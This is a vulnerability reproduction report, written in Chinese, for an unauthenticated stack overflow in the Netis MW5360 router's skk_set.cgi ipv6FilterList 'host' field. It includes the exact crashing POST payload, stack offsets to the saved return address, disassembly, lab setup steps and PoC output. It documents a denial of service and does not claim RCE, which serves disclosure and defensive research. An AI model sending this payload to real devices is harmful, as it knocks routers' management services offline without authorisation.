# VULN-mw5360-38-stkof-ipv6filterlist-host —— Netis MW5360 V1.0.1.7563 skk_set.cgi ipv6FilterList host 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→ `skk_set` 0x419790 →
  `loop_set` 0x4193b4 → `setTblList` 0x41653c → `loop_setTbl` 0x41552c 的 **type 11 分支**（0x416118）
- 类型：CWE-121 栈缓冲区溢出 —— type 11 分支在 0x416134 `jal sscanf`，格式串是 0x427a90 `%d,%s`，
  第二段没有任何宽度限制，直接写进 `$fp+0x40` 的 0x100 字节栈缓冲区（函数入口 0x415550..0x415564 `memset` 的就是它）。
  该缓冲区到保存的 `$ra`（`$fp+0x1d4`）是 0x194 = **404** 字节
- 触发（单发未认证请求，无 Cookie）：
  `POST /cgi-bin/skk_set.cgi` 表单 `ipv6FilterList=add`、`rule=1`、`host=1,` + 400 个 `A` + `/64` + 4 个 `A`
  （`%s` 串 407 字节）、`proto=3`、`day=127`、`time=0:00-23:59` →
  `sscanf(value, "%d,%s", $fp+0x174, $fp+0x40)` 把 407 字节写进 `$fp+0x40`（外加结尾 NUL 落在 `$fp+0x1d7`），
  保存的 `$ra` 变成 0x00414141（`0x1d4..0x1d6` = `'A'`，`0x1d7` = NUL）；函数收尾 `lw $ra,0x1d4($sp); jr $ra` → SIGSEGV
- 可观察现象（对照 → 触发）：
  - 对照：`ipv6FilterList=add`、`host=1,::/128` → HTTP 200 `["SUCCESS"]`，随后 `GET skk_get.cgi?app=all`
    出现 `"host":"1 ::/128"`，`/var/log/boa.log` 无 `segv_handler`
  - 触发：`host=1,` + 407 字节串 → HTTP 200 **空 body**（CGI 在打印状态字之前死掉），
    `/var/log/boa.log` 新增 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`
    （二进制自带 segv_handler 0x407190 捕获 SIGSEGV）；下一条 `skk_set.cgi` → `["LOCK"]`
    （死掉的 CGI 留下的全局锁，实测 3 次 LOCK 后自动清掉），`GET /login.html` 仍 200（boa 没死）
- 证据（本目录）：
  - `evidence/VULN-mw5360-38-stkof-ipv6filterlist-host.pcap` —— 150 帧真实抓包（sha256 `3513d765fc53ba3388fd8de3a72583748913b9d4f911069a098842075cd0fe48`）
  - `poc/vuln-mw5360-38-stkof-ipv6filterlist-host.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发、稳定崩掉 skk_set 的 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**

（说明：只计“未认证稳定崩溃/拒绝服务”的 A:H；溢出覆盖保存的 `$ra` 为本 PoC 的 0x00414141，
未进一步验证可控跳转/代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi?app=routerState` 确认 `login_flag=0`。
- 不需要非默认配置：容器出厂 MIB 即可（默认 `ipv6FilterNum=0`）。
- `host` 字段没有黑名单过滤；表单值是标准 `application/x-www-form-urlencoded`，`A`、`/`、`,`、数字都原样到达 handler。
- 值形状约束：`%d,%s` 要求第一段是数字（如 `1`），逗号后才是溢出的 `%s` 串；`%s` 以空白字符终止，所以
  payload 不能含空格。
- 为什么 payload 里放一个 `/`：sscanf 之后 0x416148 `strchr(buf,'/')` 若返回 NULL，下一句 0x416158
  `sb $zero,($t8)` 会在地址 0 上写 0（另一种崩法），为了走「正常路径直到 epilogue」我们保留一个 `/`
  （放在偏移 400，正好在被 strlen 扫到的范围内）。
- 溢出距离：`$fp+0x40`（0x100 缓冲）→ `$fp+0x1cc`（保存的 `$s0`）/ `$fp+0x1d0`（保存的 `$fp`）
  / `$fp+0x1d4`（保存的 `$ra`）。`0x1d4 - 0x40 = 0x194 = 404`。
  本 PoC 的 407 字节 `%s` 串：`0x1d4..0x1d6` = `'A'`，`0x1d7` = sscanf 写入的结尾 NUL → `$ra = 0x00414141`。
- 溢出后还能跑完当前循环：`$fp+0x1d8..0x1e4` 是 4 个实参的溢出槽（ctx/name/table/pMib），
  407 字节的串止于 `0x1d7`，四槽完好，所以后续子字段解析与 epilogue 都能走到。
- **与已有条目的边界**：
  - `CVE-2026-76071`（本交付已有）是**同一函数内另一条 sscanf**：`%d,%[^,],%[^,]`（0x41620c，格式串 0x427a98），
    命中 `ipFilterList` 子表的 `srcHost`/`destHost`（type 12，`$fp+0x150`/`$fp+0x160`）。
  - 本条是 `ipv6FilterList` 子表的 `host` 字段，type=11，格式串 0x427a90 `%d,%s`，缓冲区 `$fp+0x40`，
    调用点 0x416134 —— 不同的字段、不同的格式串、不同的缓冲区、不同的调用点。
  - 与 `CVE-2026-152159`（type 6 的 `lanIpAddr` 分支 `strcpy` 到 `$fp+0x40`）同样不是同一分支：
    那是 type 6 的 `strcpy`，这是 type 11 的 `sscanf("%d,%s")`。
- 复现要求容器是「出厂态、boa.log 干净」：崩溃后 `skk_set.cgi` 会短暂返回 `["LOCK"]`（锁文件残留）。
- 未验证：真实设备上是否同样，以及溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像仓库名前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 aarch64 host wrapper，
  `execv("/qemu-mipsel-static", ...)` 实际执行未改动的 vendor `/bin/netis.cgi.mips`，
  md5 `e264cedad720220be1f89b5be370f5e2`、178336 字节，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器：`docker run -itdP --name mw5360_toolres_8 <镜像>`（只发布 80/tcp；`docker port` 现查，本次宿主端口 56524）
- 容器内观测（lab 特有）：`docker exec <容器> /hostbin/busybox sh -c 'cat /var/log/boa.log'`；
  PoC 通过 `docker ps` 按端口反查容器名，属于 lab 辅助步，真实设备上不需要。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求 boa.log 里没有 segv_handler）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_toolres_8 "$IMG"
PORT=$(docker port mw5360_toolres_8 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200（有界循环）

# 2) 手动跑 PoC（可选；跑完容器处于已崩态，再跑须换新容器）
python3 poc/vuln-mw5360-38-stkof-ipv6filterlist-host.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（本次交付证据即由此生成）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-38-stkof-ipv6filterlist-host.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-38-stkof-ipv6filterlist-host \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest

# 4) 交付门禁自查
bash $KIT/scripts/delivery-check.sh /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-38-stkof-ipv6filterlist-host.pcap`，150 帧，60784 字节
- sha256：`3513d765fc53ba3388fd8de3a72583748913b9d4f911069a098842075cd0fe48`
- 本次运行 nonce：`RV-c25871ab1119b276565f58ea`（`X-Repro-Nonce` 头，PCAP 原始字节里出现 9 次 = 本次 9 个 HTTP 请求，repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56524,http -Y http`）：

```
5    GET   /cgi-bin/skk_get.cgi?app=routerState                                  -> 25  200 (login_flag=0 未登录基线)
34   POST  /cgi-bin/skk_set.cgi (对照: 83 字节表单, ipv6FilterList=add & host=1,::/128) -> 39  200 ["SUCCESS"]
47   GET   /cgi-bin/skk_get.cgi?app=all                                         -> 65  200 (JSON 含 "host":"1 ::/128")
74   POST  /cgi-bin/skk_set.cgi (触发: 480 字节表单, host=1,<407 字节 %s 串>)     -> 78  200 空 body
88   POST  /cgi-bin/skk_set.cgi (崩后)                                          -> 93  200 ["LOCK"]
103  POST  /cgi-bin/skk_set.cgi                                                 -> 107 200 ["LOCK"]
116  POST  /cgi-bin/skk_set.cgi                                                 -> 121 200 ["LOCK"]
130  POST  /cgi-bin/skk_set.cgi (锁清后对照)                                      -> 135 200 ["SUCCESS"]
143  GET   /login.html                                                          -> 145 200 (5107 字节, boa 存活)
```

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
target=http://127.0.0.1:56524 nonce=RV-c25871ab1119b276565f58ea
container=mw5360_toolres_8
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: ipv6FilterList=add host=1,::/128 -> ["SUCCESS"] and no segv: HTTP 200 body='["SUCCESS"]' segv_count 0->0
[PASS] control readback: skk_get.cgi?app=all shows the new entry host "1 ::/128": HTTP 200 len=18991 has_host=True
trigger host=1,<400 x A + /64 + 4 x A> -> HTTP 200 body=''
[PASS] trigger: host=1,<407-byte value> does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] control after lock clears: short host -> ["SUCCESS"], no new segv: resp=200 '["SUCCESS"]' segv_count 1->1
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
[PASS] static: netis.cgi.mips has the '%d,%s' sscanf format, libapmib.so and access_control.js name ipv6FilterList: fmt_lines=1 mib_lines=1 js_lines=8
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi ipv6FilterList=add host=1,<400 x A + /64 + 4 x A> (407-byte %s string) crashed netis.cgi in loop_setTbl type 11 (sscanf '%d,%s' at 0x416134 into $fp+0x40 0x100 buffer, $ra at +404): HTTP 200 empty body, boa.log gained './skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> ["LOCK"]; control host=1,::/128 -> ["SUCCESS"] and json host "1 ::/128", no segv; login_flag=0
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
后续 `skk_set.cgi` 返回 `["LOCK"]`（3 次左右后自动清掉，随后短 `host` 对照又 `["SUCCESS"]`）；
`boa` 仍在服务（`/login.html` 200）；`skk_get.cgi` 正常（`login_flag=0`）。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- CGI 分发表 0x43a8c0（12 字节表项 `{name, fn, flags}`）：`skk_set.cgi` → 0x419790 `skk_set`。
- 调用链：`skk_set` 0x419790 → `loop_set` 0x4193b4 → `setTblList` 0x41653c → `loop_setTbl` 0x41552c。
- `setTblList`（0x41653c）读表单 `wl_idx`（若有）后，对 `mib_table`（0x43d5d8，运行时在 .bss 的
  0x44 字节表项数组）调用 `loop_setTbl`。表项布局：名字**内联**在 +4（`char[]`，不是指针），
  type 在 +0x2c，pMib 偏移在 +0x30，size 在 +0x38（u16），stride 在 +0x3a（u16），sub 子表指针在 +0x3c。
  从运行时内存快照（见下）读到的 `mib_table` 中：
  - `ipv6FilterList`：第 104 项，type=30（列表），offset=0x258a，size=1872，stride=78，sub 指向
    libapmib.so 数据段里的子表（元素布局如下）
  - 该子表 7 个字段：`comment` type16、`rule` type0、**`host` type11、offset 0x21、size 34、stride 34**、
    `proto` type0、`port` type13、`day` type1、`time` type14；第 8 项 f0=0 为终止项
- `loop_setTbl` prologue（0x41552c）：`addiu $sp,$sp,-0x1d8; sw $ra,0x1d4($sp); sw $fp,0x1d0($sp);
  sw $s0,0x1cc($sp); move $fp,$sp; sw $a0..$a3,0x1d8..0x1e4($fp)`；随后 0x415550..0x415564
  `memset($fp+0x40, 0, 0x100)`（type 分支共享的 0x100 字节缓冲）。
- 列表类型处理：0x4155d8 起 `sltiu type,0x12` 分流；type≥18 走列表分支（0x4155e8），
  0x415618 `strcmp(value,"add")`，通过后 0x4156c4 `malloc(stride=78)` + memset，0x415730
  递归 `loop_setTbl(ctx, name, sub_table, buf)` 解析子字段。
- type 11 分支 0x416118：
  ```
  0x416118 addiu $v0, $fp, 0x174        ; &int
  0x41611c addiu $t8, $fp, 0x40         ; &buf (0x100)
  0x416120 lw    $a0, 0x34($fp)         ; 表单值字符串
  0x416128 addiu $a1, 0x427a90          ; "%d,%s"
  0x41612c move  $a2, $v0
  0x416130 move  $a3, $t8
  0x416134 jal   0x42a180               ; sscanf
  ...
  0x416148 jal   0x42a4c0               ; strchr(buf, '/')
  0x416158 sb    $zero, ($t8)           ; 把 '/' 换成 NUL
  0x416168 jal   0x42a450               ; atoi(ptr+1) -> $fp+0x175 字节
  0x416194 jal   0x429b30               ; inet_pton(AF_INET, buf, $fp+0x176)
  0x4161d8 jal   0x429c40               ; memcpy(pMib+off, $fp+0x174, 0x22)
  0x4161e0 j     0x4164e8               ; 回到循环尾
  ```
  无宽度的 `%s` 每次写入 407 字节 → 溢出 0x100 缓冲 → 覆盖保存的 `$ra`。
- 收尾 0x416520：`move $sp,$fp; lw $ra,0x1d4($sp); lw $fp,0x1d0($sp); lw $s0,0x1cc($sp);
  addiu $sp,$sp,0x1d8; jr $ra` → `$ra` = 0x00414141 → SIGSEGV，segv_handler 打印
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`。
- 运行时表数据来源（lab 分析手段，不写进 PoC 的判定）：在容器里用 `/bin/netis.cgi.mips` 以
  挂起 stdin 的方式起进程（`CONTENT_LENGTH` 设置但不喂数据，卡在 read_cgi_input），
  然后 `dd if=/proc/<pid>/mem` 读出 0x400000 起的映像（0x43d5d8 的 mib_table）与
  libapmib.so 数据段（子表），解析出上面的字段表。这是确定「哪个字段是 type 11」的依据。
- `netis.cgi.mips` 中 `%d,%s` 格式串 ASCII 恰好 1 处（0x427a90）；`libapmib.so` 与
  `js/access_control.js` 中 `ipv6FilterList` 可检索到（PoC 的静态检查项）。
- 前端 `js/access_control.js` 第 1281 行附近构造：`param.host = ipv6_host + "," + addr + "/" + prefix`
  → 与本 PoC 的 `host` 形状一致（`1,::/128`）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 容器刚起 | boa.log 无 segv；login_flag=0 | segv_count=0、login_flag=0 |
| 对照 | `ipv6FilterList=add & host=1,::/128 & rule=1 & proto=3 & day=127 & time=0:00-23:59` | 200 `["SUCCESS"]`，无 segv | 200 `["SUCCESS"]`、segv_count 0→0 |
| 对照回读 | `GET skk_get.cgi?app=all` | JSON 里出现 `"host":"1 ::/128"` | 有，len=18991 |
| 触发 | 同参数但 `host=1,` + 400×`A` + `/64` + 4×`A` | 非 `["SUCCESS"]`（CGI 中途死） | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 新增 `skk_set.cgi` 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，segv_count 0→1 |
| 崩溃后 | 再发 `skk_set.cgi` | `["LOCK"]` | 200 `["LOCK"]` |
| 锁清后对照 | 短 host 重试 | 重新 `["SUCCESS"]`，无新 segv | `["SUCCESS"]`、segv_count 1→1 |
| 服务存活 | `GET /login.html` | 200 | 200 |
| 静态 | `%d,%s`、`ipv6FilterList` | 存在 | fmt=1、libapmib=1、js=8 |

判定：同时满足「对照成功且无 segv + 触发稳定 SIGSEGV（skk_set 的 segv_handler 行）+
HTTP 200 空 body + 崩溃后 LOCK/恢复」→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出把保存的 `$ra` 覆盖为 0x00414141，稳定 SIGSEGV；但没有构造可控跳转
  （qemu-user 下栈地址随 ASLR 变，也没有可用的固定 gadget），故 CVSS 只按 A:H 记 7.5，不声称执行流控制。
- **阈值未逐字节标定**：静态给出 `$ra` 偏移 404（`$fp+0x40` 起）；实测只覆盖了短值（不崩）与
  407 字节（崩）两个点（外加 409 字节形态在同批排查中也崩），没有逐字节扫描 256..407 的临界值。
- **无 `/` 的形态另算**：`host=1,` + 长串但不含 `/` 时，`strchr` 返回 0，`sb $zero,($t8)` 触发空指针写
  （SIGSEGV 在另一处）；这条也崩，但本条目只按带 `/` 的形态计，避免把两个崩点混写。
- **只测了 `add` 分支**：`ipv6FilterList=mod`/`del` 等其它动作没有单独验证（同一条 type 11 分支，理论同路）。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 skk_set.cgi 是否还免认证未验证。
- **只测了这一条固件/这一版镜像**（MW5360 V1.0.1.7563）；未上真机（qemu-mipsel-static 11.1.2 lab）。
- **未穷举其它 type 11/13/14/15 字段**：运行时表快照中 type 11 只有 `ipv6FilterList` 的 `host` 一个；
  type 13/14/15 是 `%d:%d-%d:%d` 之类的纯整数格式，不构成同类溢出（未逐条验证）。
- **与 CVE-2026-76071 的关系**：同一 loop_setTbl 函数内的另一条 sscanf 站点已按 CVE-2026-76071 交付；
  本条按不同字段/不同格式串/不同调用点单列，未把它并入 76071，也未声称对 76071 的修复会/不会顺带修掉本条。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件相关交付：`REPORT-CVE-2026-76071.md`（loop_setTbl 的另一条 sscanf：ipFilterList srcHost/destHost）、
  `REPORT-CVE-2026-152159.md`（loop_setTbl type 6 的 strcpy 溢出）、
  `REPORT-VULN-mw5360-37-stkof-gettoolsresults-line.md`（get_tools_results 结果文件长行溢出）
